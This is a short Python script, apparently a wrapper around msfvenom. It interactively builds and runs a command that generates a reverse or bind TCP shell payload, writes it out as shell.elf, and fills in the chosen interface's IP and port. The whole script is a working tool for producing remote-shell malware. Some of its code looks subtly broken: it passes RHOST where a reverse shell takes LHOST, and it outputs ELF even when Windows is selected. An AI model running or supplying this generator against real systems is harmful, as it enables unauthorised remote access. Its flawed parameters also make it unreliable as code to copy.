#!/bin/python3

import os
import socket
import fcntl
import struct
import platform
import sys

if not platform.system() == "Linux":
    print(f"{platform.system()} detected, this script only runs on linux, exiting...")
    sys.exit(1)

command = "msfvenom -p"

def user_choice(options):
    while True:
        index = 0
        for item in options:
            index += 1
            print(f"{index}: {item}")
        try:
            user_input = int(input("Enter your choice: "))
            if command == "msfvenom -p":
                return f"{command} {options[user_input-1]}"

            return f"{command}/{options[user_input-1]}"
        except:
            print(f"Input not ok! Try entering a number from 1-{len(options)}")

def select_port():
    while True:
        try:
            user_input = int(input("Enter your desired port: "))
            if user_input > 0 and user_input < 65536:
                return user_input
            else:
                raise
        except:
            print(f"Input not ok! Please enter a valid port number")

def get_ip(interface):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    iface = struct.pack("256s", interface.encode()[:15])
    try:
        result = fcntl.ioctl(s.fileno(), 0x8915, iface)
        return socket.inet_ntoa(result[20:24])
    except OSError:
        return None
    finally:
        s.close()

options = ["linux", "windows"]
command = user_choice(options)

options = ["x64", "x86"]
command = user_choice(options)

options = ["shell_reverse_tcp", "shell_bind_tcp"]
command = user_choice(options)

port = select_port()

interfaces = os.listdir('/sys/class/net/')
for index, item in enumerate(interfaces, start=1):
    print(f"{index}: {item}")

while True:
    try:
        user_input = int(input("Enter your choice: "))
        if 1 <= user_input <= len(interfaces):
            chosen_iface = interfaces[user_input - 1]
            ip = get_ip(chosen_iface)
            if ip:
                break
            print(f"Interface '{chosen_iface}' has no IPv4 address. Please choose another.")
        else:
            print(f"Input not ok! Try entering a number from 1-{len(interfaces)}")
    except ValueError:
        print(f"Input not ok! Try entering a number from 1-{len(interfaces)}")

command = f"{command} RHOST={ip} LPORT={port} -f elf > shell.elf"

print("Generating shell...")

os.system(command)

print(command)
